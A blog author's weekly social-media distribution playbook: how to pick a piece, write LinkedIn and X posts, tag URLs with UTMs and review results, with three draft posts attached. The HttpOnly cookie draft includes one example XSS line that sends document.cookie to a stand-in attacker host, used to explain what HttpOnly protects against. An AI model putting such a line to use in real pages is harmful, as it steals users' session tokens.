# Bitlyst — Editorial Distribution Playbook

**Positioning:** Engineering beyond the surface.  
**Home:** [bitlyst.blog](https://bitlyst.blog)  
**Profiles (personal only — no company page):** [LinkedIn](https://www.linkedin.com/in/mohsenfallahnjd/) · [X](https://x.com/themohsenme)

This file is the weekly distribution workflow. Writing still follows [WRITING_GUIDE.md](WRITING_GUIDE.md). Do not use this playbook to invent a posting calendar that eats writing time.

**Default cadence:** one piece promoted per week. LinkedIn first, then X. Syndication only when the piece meets the bar in §9.

The example posts at the end are drafts for this playbook. They have not been published.

---

## Weekly checklist (~2 hours)

| Step | Time | What you do |
|------|------|-------------|
| 1. Select | 15 min | Pick **one** Article or Note using §A. Skip the week if nothing qualifies. |
| 2. Extract | 15 min | Write the one-sentence insight (§B). If you cannot, pick a different piece. |
| 3. Write | 30–45 min | LinkedIn post, then a **rewritten** X post or short thread (§C–D). |
| 4. Visual | 5 min | Attach the existing 1200×630 cover (§E). Almost never make a new image. |
| 5. Publish | 15 min | LinkedIn → X → optional one syndication target (§9). Canonical Bitlyst URL with UTMs (§F). |
| 6. Log | 10 min | Date, slug, channels, UTM campaign, one line of result next week (§H). |
| 7. Adjust | with step 6 | Promote formats that actually send readers; stop repeating formats that do not. |

**Writing time is separate.** The 4–6 hour week is roughly **2–4 hours writing + ~2 hours distribution**. Do not post daily. Do not “feed the channels” with leftover posts.

---

## A. Content selection

Promote a piece when a working engineer can take away one sharp observation **without opening the article**.

**Prefer**

- Unexpected behavior that follows the spec (`Promise.all` does not cancel; `[10, 9, 1].sort()`).
- Evidence-backed investigations (a measured number, a named source, a runnable snippet).
- Practical lessons with honest stakes (“use this when…; skip it when…”).
- Discussion potential — a real trade-off, not a trivia fact.
- Series flagships: **Behind the Scenes**, **Under the Benchmark**, a Common Mistake people actually hit.
- Pieces already in `featuredIn` (HackerNoon, JavaScript Weekly, etc.) when they have not been posted on LinkedIn/X recently.

**Skip (even if newly published)**

- News briefs (`/news/*`) — they expire; RSS is enough.
- Anything whose insight is “here is a tutorial of X” with no surprise.
- Book Bites, unless one idea is strong enough to stand alone.
- A second post on the same mechanism as last week.
- Drafts, and anything you would not defend in a code review.

**Do not promote every published article.** The archive is ~100 posts. Most of them can wait until they are the best match for a given week.

**Tie-breakers when several qualify**

1. Newest flagship you have not posted yet.
2. Evergreen post that `/admin` shows is quiet but still relevant.
3. A short Engineering Note if the week’s article is already heavy — Notes are for X (and a short LinkedIn), not for syndication.

---

## B. Extracting the main insight

The social post is not a trailer. Someone who never clicks should still walk away with the engineering point.

**Method (write these four lines before any copy)**

1. **Observation** — what happens, in one sentence, with no pitch.
2. **Why** — the mechanism, in plain words (the mental model from the article).
3. **Stakes** — when it matters, and when it does not.
4. **Proof** — one number, one snippet, or one named source **already in the article**. Do not invent benchmarks, quotes, or “I saw this in production” stories.

If line 1 needs the article title to make sense, the piece is not ready to distribute. Pick another.

**Voice (same as the blog)**

- Colleague over coffee. “You”, short paragraphs, plain words before jargon.
- First person only for things that really happened.
- No “I’m excited to share”, “unpopular opinion”, “hot take”, “this will blow your mind”, “agree?”, “like if you learned something”.
- No emoji in the first line. At most one in the whole post.
- Never inflate a number. If Next.js measured it, say Next.js measured it. If you measured it on your Mac, say that.

**Canonical link always.** Articles: `https://bitlyst.blog/p/{slug}`. Notes: `https://bitlyst.blog/notes/{slug}`. Lab (when it exists): `https://bitlyst.blog/lab/{slug}`. Append UTMs from §F. Do not use `bitlyst.vercel.app` or `/blog/`.

---

## C. LinkedIn (primary channel)

Publish from **[linkedin.com/in/mohsenfallahnjd](https://www.linkedin.com/in/mohsenfallahnjd/)** as yourself, author of Bitlyst. Do not create a LinkedIn company page.

**Structure**

1. **Opening (1–2 lines)** — the surprising fact or bug. No preamble.
2. **Context** — the situation a reader already recognizes.
3. **Insight** — the mechanism / mental model.
4. **Support** — one example, one table-worth of contrast, or one measured number with its source.
5. **Link** — one sentence of what the article adds (limits, interview phrasing, cheat sheet), then the canonical URL.
6. **Optional question** — a genuine engineering choice, not engagement bait. Skip it if the insight already stands.

Aim for **~150–300 words**. LinkedIn allows 3,000; shorter is more likely to be read. Line breaks between every 1–3 sentences. No hashtag walls; at most two specific tags (`#Nextjs`, `#JavaScript`) at the end, or none.

**Attach** the article cover (1200×630 JPEG from `public/assets/`). LinkedIn uses it as the image; the link still sits in the body so UTMs are under your control. Do not rely on LinkedIn’s link unfurl as the only URL.

### Annotated example 1 — Behind the Scenes #1

| Beat | What it does |
|------|----------------|
| Opening | Next.js’s own 200-request run: 23.4s CPU → 4.5s. |
| Context | `route.go` next to `route.ts` in the same `app/` folder. |
| Insight | Three bottlenecks, not “Go is faster.” Native binary, all cores, Node off the front door. |
| Support | Independent M2 Pro note: ~2× per-core became 10.6× at 50 concurrent because Go used 10 cores and Node used 1. |
| Stakes | Keep `route.ts` when the route mostly awaits a database. |
| Question | When would you actually put a route in Go? |

Full paste-ready copy: [Example 1](#example-1--nextjs-route-go).

### Annotated example 2 — HttpOnly cookies (featured on HackerNoon)

| Beat | What it does |
|------|----------------|
| Opening | `document.cookie` on a logged-in site — the session cookie is usually missing. |
| Insight | Sealed envelope: the browser carries it; scripts cannot open it. |
| Stakes | Stops token theft via XSS, **not** XSS itself. Injected `fetch` still sends the cookie. |
| Support | `HttpOnly` + `Secure` + `SameSite`; set from the server, never from `document.cookie`. |
| Question | Session cookie or `localStorage` JWT — what does your app actually use? |

Full paste-ready copy: [Example 2](#example-2--httponly-cookies).

---

## D. X (secondary channel)

Publish from **[@themohsenme](https://x.com/themohsenme)**. Same insight as LinkedIn, **rewritten**. Do not paste the LinkedIn post and cut it at 280 characters.

**Single post (default)**

- One observation + why, then the link.
- Links count as 23 characters (`t.co`). Budget ~250 characters of text.
- Put the URL on its own last line so it stays tappable.
- No thread emoji, no “1/n” unless it is actually a thread.

**Thread (only when the insight has 3+ moving parts)**

- **Post 1:** the observation. No link yet — the hook has to work in the timeline.
- **Middle posts:** one mechanism each. Short. One number or one code-shaped fact per post.
- **Last post:** honest stakes + canonical URL with UTMs.
- Cap at **4–5 posts**. If you need more, you picked the wrong piece or you are rewriting the article.

**Notes** fit a single post. Flagships (Go routes, V8 shapes, HttpOnly) can be a short thread.

**Do not** screenshot the LinkedIn post onto X. **Do not** attach a different claim than LinkedIn; people will see both.

---

## E. Visual assets

The existing system is enough. Do not invent a second brand for social.

**Use the article cover** (`cover` in frontmatter, file under `public/assets/`, 1200×630, royal-blue editorial illustration). That is already the hero, the card thumbnail, and the Open Graph image for almost every post. All three Engineering Notes currently have covers too.

**Use the generated OG card** only when there is no cover:

```
https://bitlyst.blog/og?slug={slug}
https://bitlyst.blog/og?kind=note&slug={slug}
https://bitlyst.blog/og?kind=news&slug={slug}
```

(`kind=lab` is not implemented yet; Lab is empty. Until P3.2, a Lab post with a cover is fine; one without a cover will unfurl poorly.)

**A custom social visual is justified only when**

- The insight **is** a number comparison and a simple two-row graphic would beat the cover (rare; the cover already acts out the mental model), or
- You are quoting a diagram that already exists in the article (export/screenshot of that diagram — do not redraw a new style).

**Otherwise skip it.** Five extra minutes on a new image is time taken from writing. LinkedIn and X both accept 1200×630; that ratio is the cover template.

**Known gap:** the default site OG image and `/og` fallback still say “Bite-sized JavaScript, React, and Next.js tips.” Article covers are unaffected. Fix is P3.2, not a reason to hand-make cards.

---

## F. UTM convention

Add query params on every outbound Bitlyst URL you post. Do not add them to canonical tags, RSS, sitemap, or in-article links.

| Param | Values | Meaning |
|-------|--------|---------|
| `utm_source` | `linkedin`, `x`, `devto`, `dailydev`, `hackernoon` | Where the click happened |
| `utm_medium` | `social`, `syndication`, `referral` | `social` = LinkedIn/X; `syndication` = full or edited reprint (dev.to, HackerNoon); `referral` = link-only feeds (daily.dev) |
| `utm_campaign` | series key or `evergreen` / `notes` | `behind-the-scenes`, `under-the-benchmark`, `common-mistakes`, `nextjs-field-notes`, `engineering`, `js-plot-twists`, `book-bites`, `notes`, `evergreen` |
| `utm_content` | `{slug}` or `{slug}-{variant}` | Article/Note slug. Add `-thread` / `-short` only if you ship two posts for the same piece in one week |

**Examples**

LinkedIn, Behind the Scenes #1:

```
https://bitlyst.blog/p/nextjs-go-routes-behind-the-scenes?utm_source=linkedin&utm_medium=social&utm_campaign=behind-the-scenes&utm_content=nextjs-go-routes-behind-the-scenes
```

X single post, same article:

```
https://bitlyst.blog/p/nextjs-go-routes-behind-the-scenes?utm_source=x&utm_medium=social&utm_campaign=behind-the-scenes&utm_content=nextjs-go-routes-behind-the-scenes
```

X thread last post (variant):

```
https://bitlyst.blog/p/nextjs-go-routes-behind-the-scenes?utm_source=x&utm_medium=social&utm_campaign=behind-the-scenes&utm_content=nextjs-go-routes-behind-the-scenes-thread
```

LinkedIn, HttpOnly (no series → `evergreen`):

```
https://bitlyst.blog/p/httpOnly-cookies-guide?utm_source=linkedin&utm_medium=social&utm_campaign=evergreen&utm_content=httpOnly-cookies-guide
```

X, Engineering Note:

```
https://bitlyst.blog/notes/promise-all-does-not-cancel-requests?utm_source=x&utm_medium=social&utm_campaign=notes&utm_content=promise-all-does-not-cancel-requests
```

daily.dev link share:

```
https://bitlyst.blog/p/nextjs-go-routes-behind-the-scenes?utm_source=dailydev&utm_medium=referral&utm_campaign=behind-the-scenes&utm_content=nextjs-go-routes-behind-the-scenes
```

dev.to canonical still points at the **clean** `/p/{slug}` URL (the script sets that). If you paste a URL into a Squad comment by hand, use the UTM form above.

Read results in GTM → GA4 (or Vercel Analytics referrers) filtered by `utm_source`. `/admin` Redis views **do not** store UTMs — do not expect channel splits there.

---

## G. Publishing rhythm

| Bucket | Hours / week | What it is |
|--------|----------------|------------|
| **Writing** | 2–4 | New article, Note, or Lab. Follow WRITING_GUIDE.md. |
| **Distribution** | ~2 | This file. One piece, two networks, optional one syndicate. |

**Sustainable default**

- **1 LinkedIn post / week** on the selected piece.
- **1 X post or one short thread / week** on the same insight, same day or the next morning.
- **Syndication: 0–1 / month**, not per post.

If a week has no qualifying piece, post nothing. A quiet week is cheaper than a weak post.

**Do not**

- Post every day “for the algorithm.”
- Recycle the same article on LinkedIn more often than ~8–12 weeks, unless an outlet just featured it (`featuredIn`) — then one follow-up is fair.
- Cross-post Notes to Medium / HackerNoon / dev.to.

---

## H. Performance review

Reuse what already exists. Do not build another dashboard.

| Question | Where to look | Cadence |
|----------|----------------|---------|
| Did LinkedIn/X send anyone? | GTM → GA4 (or Vercel Analytics) landing pages with `utm_source=linkedin` / `x` | Weekly, 10 min |
| Did the article get reads? | `/admin` — that slug’s 7-day views vs previous 7 days | Weekly |
| Did people react on-site? | `/admin` reactions + comments for that slug | Weekly |
| Did the social post itself land? | Native LinkedIn / X impressions and replies — directional only | Weekly |
| Newsletter signups | Resend audience count this week vs last. (A `newsletter_subscribe` GTM event is **not shipped yet** — P3.4.) | Weekly, plus after each digest |
| Returning readers | GA4 returning users, if GTM is wired to GA4. `VisitTracker` is localStorage only — ignore it for site-wide returning-reader claims. | Monthly |
| Format mix | Compare `/admin` slugs: articles vs `/notes/*` vs series. Lab will show up once it has entries. | Monthly |

**Weekly log (keep privately — not in the repo)**

```
date | slug | channel | utm_campaign | impressions | site landings | /admin views 7d | note
```

After two weeks, write one sentence: which channel sent traffic. Promote that format next. If neither LinkedIn nor X sends landings, the insight was too thin or the hook was a pitch — fix the copy, do not add tools.

**What these tools cannot tell you today**

- `/admin` has no referrer or UTM breakdown.
- GTM is loaded (`NEXT_PUBLIC_GTM_ID`) but the app sends **no custom events**.
- Newsletter form copy is still generic; there is no in-app conversion event.
- Vercel Speed Insights is for Core Web Vitals, not growth.

Those gaps are P3.4 / P3.5. Until then, UTMs + GA4/Vercel + `/admin` + Resend are enough to decide “post this kind of thing again or not.”

---

## 9. Syndication (optional, not weekly)

Scripts already exist: `bun scripts/devto.ts`, `dailydev.ts`, `medium.ts`, `hackernoon.ts`. They set canonical URLs / “First Seen At”. **Do not run `--all` as a habit.**

| Channel | When | How |
|---------|------|-----|
| **HackerNoon** | Flagship investigation or a piece with a clean mental model. They have already featured three Bitlyst articles. | Manual paste (`bun scripts/hackernoon.ts {slug}`). Record `hackernoon: "{url}"` in frontmatter. |
| **daily.dev** | Same bar as LinkedIn. **Link post only**, not a full reprint. API posting needs a paid Squad; `--dry` + manual share is fine. | Canonical URL + short commentary from the insight line. |
| **dev.to** | Occasional evergreen investigation. Always `canonical_url` = Bitlyst. | `bun scripts/devto.ts {slug}` (draft by default). Record `devto: "{url}"`. |
| **Medium** | **Skip by default.** Closed API, paste-only, weak overlap. | — |

**Never syndicate:** Engineering Notes, news briefs, drafts, frontmatter `devto: false` / `hackernoon: false` / `medium: false` / `dailydev: false`.

**Caution:** `.github/workflows/devto.yml` currently drafts **every** changed `docs/*.mdx` on push to `main`. Until P3.3 changes that, prefer explicit slugs via `workflow_dispatch` and do not treat CI as a publishing decision.

---

## Example posts (unpublished drafts)

Numbers and mechanisms below are taken from the live MDX. Do not “improve” them.

---

### Example 1 — Next.js `route.go`

- Article: [Next.js route.go: Why Go Routes Are Faster](https://bitlyst.blog/p/nextjs-go-routes-behind-the-scenes)
- Series: Behind the Scenes #1
- Cover: `/assets/nextjs-go-routes-cover.jpg`
- Insight: `route.go` is an express lane inside the same Next.js app — native code, all cores, Node off the front door — not a second microservice.

#### LinkedIn

```
Next.js 16.5 lets you put a route.go file next to route.ts in the same app/ folder.

Same HTTP methods. Same deploy. In Next.js's own benchmark across 200 requests, active CPU time dropped from 23.4 seconds to 4.5 seconds — 81% less CPU for the same route.

That is not “Go is faster than JavaScript.” Three bottlenecks go away at once.

1. Native machine code. next build compiles every route.go directory into one binary. At request time the CPU runs machine instructions. No V8 warmup on that path.

2. Every core, one process. A Node process runs your route code on one core — the event loop. Go schedules goroutines across every core in that same process. Independent numbers on a 10-core M2 Pro: a roughly 2× per-core lead on prime counting became 10.6× throughput at 50 concurrent requests, because Go used all 10 cores and Node used 1.

3. Node off the front door. Even a Go handler still pays if Node parses the request and proxies it. Next.js 16.5 started rewriting next start in Go (--experimental-new-server). That front server owns the public port and sends route.go traffic straight to Go. Skipping the Node hop raised throughput from 5,956 to 25,818 req/s (4.3×) in Next.js's benchmarks.

The honest limit: if the route mostly awaits Postgres, Go will not make the database faster. Keep those as route.ts. route.go is still experimental, always dynamic, and needs Turbopack and Go 1.24+ at build time — not at runtime.

I wrote the mental model, the three bottlenecks, and when not to bother:

https://bitlyst.blog/p/nextjs-go-routes-behind-the-scenes?utm_source=linkedin&utm_medium=social&utm_campaign=behind-the-scenes&utm_content=nextjs-go-routes-behind-the-scenes

When would you actually move a route to Go versus leave it in TypeScript?
```

#### X — single post

```
route.go in Next.js 16.5 is not “Go go brrr.”

It's three things: a native binary, all CPU cores in one process, and Node off the front door.

Next.js's own 200-request run: 23.4s active CPU → 4.5s.

https://bitlyst.blog/p/nextjs-go-routes-behind-the-scenes?utm_source=x&utm_medium=social&utm_campaign=behind-the-scenes&utm_content=nextjs-go-routes-behind-the-scenes
```

#### X — thread (use this *or* the single post, not both)

```
1/ Next.js 16.5: drop route.go next to route.ts in app/.

Same folder, same deploy. Next.js's own 200-request benchmark: active CPU 23.4s → 4.5s (81% less) for the same route.

2/ Why: native code. next build compiles every route.go directory into one binary. Request time is machine instructions, not V8 warming up a JIT.

3/ Why: cores. Node runs your route on one core (the event loop). Go runs goroutines across every core in one process.

Independent M2 Pro numbers (10 cores): ~2× per-core on prime counting became 10.6× throughput at 50 concurrent requests. Go used 10 cores. Node used 1.

4/ Why: the front door. A Go next start (--experimental-new-server) can send route.go traffic straight to Go.

Next.js: 5,956 → 25,818 req/s (4.3×) once Node is no longer in the middle.

5/ If the route mostly awaits a database, skip it. Go cannot make Postgres faster.

Limits: experimental, always dynamic, Go 1.24+ at build time only.

https://bitlyst.blog/p/nextjs-go-routes-behind-the-scenes?utm_source=x&utm_medium=social&utm_campaign=behind-the-scenes&utm_content=nextjs-go-routes-behind-the-scenes-thread
```

---

### Example 2 — HttpOnly cookies

- Article: [Understanding HttpOnly Cookies](https://bitlyst.blog/p/httpOnly-cookies-guide)
- Featured in: [HackerNoon](https://hackernoon.com/what-are-httponly-cookies-a-simple-guide-to-secure-sessions)
- Cover: `/assets/httponly-cookies-cover.jpg`
- Insight: HttpOnly is a sealed envelope the browser carries. It stops scripts stealing the token, not XSS itself.

#### LinkedIn

```
Open DevTools on a site you're logged into and type document.cookie.

The session cookie is usually missing. The browser still has it. It still sends it on every request. You just can't see it.

That's HttpOnly: a sealed envelope. The server writes it, the browser carries it, the server reads it. JavaScript on the page cannot open it, read it, or overwrite it.

What that actually buys you: if an attacker gets a script running on your page, they cannot do fetch("https://evil.example/steal?c=" + document.cookie) and walk away with the token.

What it does not buy you: XSS is still XSS. While that script runs in the tab, fetch("/api/transfer") still goes out, and the browser still attaches the cookie. HttpOnly limits token theft. It does not stop the attacker acting as the user.

Set the cookie from the server. A cookie created with document.cookie can never be HttpOnly, which defeats the point. Pair it with Secure and SameSite=Lax (or Strict). If the token currently lives in localStorage, that is the one-line theft.

https://bitlyst.blog/p/httpOnly-cookies-guide?utm_source=linkedin&utm_medium=social&utm_campaign=evergreen&utm_content=httpOnly-cookies-guide

Does your session live in an HttpOnly cookie, or in localStorage?
```

#### X — single post

```
HttpOnly is not “XSS proof.”

It's a sealed envelope: the browser sends the cookie; document.cookie cannot read it. Token theft via XSS stops. fetch() from the same tab still goes out authenticated.

Set it on the server. Client JS cannot create an HttpOnly cookie.

https://bitlyst.blog/p/httpOnly-cookies-guide?utm_source=x&utm_medium=social&utm_campaign=evergreen&utm_content=httpOnly-cookies-guide
```

---

### Example 3 — Engineering Note: `Promise.all` does not cancel

- Note: [Why Promise.all Fails Fast Without Cancelling Other In-Flight Requests](https://bitlyst.blog/notes/promise-all-does-not-cancel-requests)
- Cover: `/assets/promise-all-does-not-cancel-requests-cover.jpg`
- Insight: Fail-fast is the aggregate promise. The other fetches keep running until you abort them.

#### LinkedIn

```
Promise.all is often described as “failing fast.”

That only describes the promise it returns. The first rejection settles the outer promise and your catch runs. Every other fetch you passed in already started, and JavaScript has no built-in way to cancel a promise — so those requests keep going in the background, even though you will throw their results away.

If the inputs are client-side fetch calls and cancellation is still possible, share one AbortController, pass its signal into each fetch, and abort in catch (that catch should also cover non-OK HTTP status and JSON parse errors, not only network failures).

Aborting the signal cancels remaining browser fetches where the engine still can. It does not guarantee the server stops work it already started.

https://bitlyst.blog/notes/promise-all-does-not-cancel-requests?utm_source=linkedin&utm_medium=social&utm_campaign=notes&utm_content=promise-all-does-not-cancel-requests
```

#### X — single post

```
Promise.all “fails fast” for the promise you await.

It does not cancel the other work. Those fetches already started; JS promises have no built-in cancel.

Share an AbortController, abort in catch. That stops remaining client fetches where it still can — not the server.

https://bitlyst.blog/notes/promise-all-does-not-cancel-requests?utm_source=x&utm_medium=social&utm_campaign=notes&utm_content=promise-all-does-not-cancel-requests
```

Notes are usually **X-first**. The LinkedIn version above is optional when the Note is the week's only piece. Do not syndicate Notes.

---

## First week (suggested)

1. Publish Example 1 on LinkedIn, then the X single post (skip the thread unless you want to spend the extra 10 minutes).
2. Log the URLs and UTM campaign `behind-the-scenes`.
3. Next week: either Example 2 (evergreen + HackerNoon proof) or Example 3 (Note, lighter lift).
4. Do not syndicate until a piece clearly matches §9 — Go Routes is the first candidate for a daily.dev **link** or a HackerNoon submission, not both in the same week.
